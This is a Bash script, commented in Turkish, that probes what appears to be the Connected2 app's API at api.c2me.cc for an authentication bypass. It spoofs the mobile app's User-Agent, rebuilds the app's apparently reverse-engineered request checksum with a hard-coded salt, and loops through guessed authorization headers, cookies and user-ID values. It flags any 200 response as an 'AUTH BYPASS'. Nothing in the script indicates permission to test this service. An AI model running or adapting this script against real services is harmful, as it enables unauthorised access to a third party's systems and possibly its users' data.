#!/data/data/com.termux/files/usr/bin/bash

S="${1:-bipolar}"
BASE="https://api.c2me.cc"
UA='Connected2/3.394.1822300963 (samsung SM-S931B; Android 17; Scale/2.00)'
SLEEP=0.6

A=0x1003F; OFF=0x93; M=$(( (1 << 60) - 1 ))
SB='15CSD8J1B15A41MAS7D10UPM3G1T5'

gen_o() { python3 -c 'import random,string;print("".join(random.choices(string.ascii_letters+string.digits,k=32)))'; }
cksum() {
  python3 - "$1" << 'PY'
import sys
s=sys.argv[1]; A=0x1003F; OFF=0x93; M=(1<<60)-1
sb='15CSD8J1B15A41MAS7D10UPM3G1T5'
h=0x1865
for ch in (s+sb).encode(): h=(h*A+ch+OFF)&M
print(h)
PY
}

O=$(gen_o)
CK=$(cksum "${S}|${O}|")
TS=$(date +%s)
URL="${BASE}/b/search?s=${S}&o=${O}&checksum=${CK}&_=${TS}"

echo "================================================================"
echo " Auth Header Testi — /b/search"
echo " URL: $URL"
echo "================================================================"
echo

# 1) Header YOK (baseline)
code=$(curl -s -o /dev/null -w "%{http_code}|%{size_download}" --http2 "$URL" -H "User-Agent: $UA")
printf '%-45s %s\n' "0. Header YOK (baseline)" "$code"
sleep $SLEEP

# 2) Auth header varyantları
declare -a HEADERS=(
  "Authorization: Bearer test"
  "Authorization: test"
  "Authorization: Basic dGVzdDp0ZXN0"
  "X-Auth-Token: test"
  "X-Api-Key: test"
  "X-API-Key: test"
  "Api-Key: test"
  "X-Device-Id: test"
  "X-Device-ID: 0000000000000000"
  "X-Signature: test"
  "X-Checksum: test"
  "Cookie: session=test"
  "Cookie: token=test"
  "X-Session: test"
  "X-User-Id: 1"
  "X-Client-Id: test"
  "X-Client-Version: 3.394.1822300963"
  "X-Platform: android"
  "X-App-Version: 3.394.1822300963"
)

for H in "${HEADERS[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}|%{size_download}" --http2 "$URL" \
    -H "User-Agent: $UA" -H "$H")
  printf '%-45s %s\n' "$H" "$code"
  sleep $SLEEP
done

echo
echo "================================================================"
echo " 401 kalanlar = header yok sayılıyor"
echo " 403/400 dönenler = DOĞRU HEADER, yanlış değer → bir sonraki adım"
echo " 200 dönen = AUTH BYPASS! 🎉"
echo "================================================================"
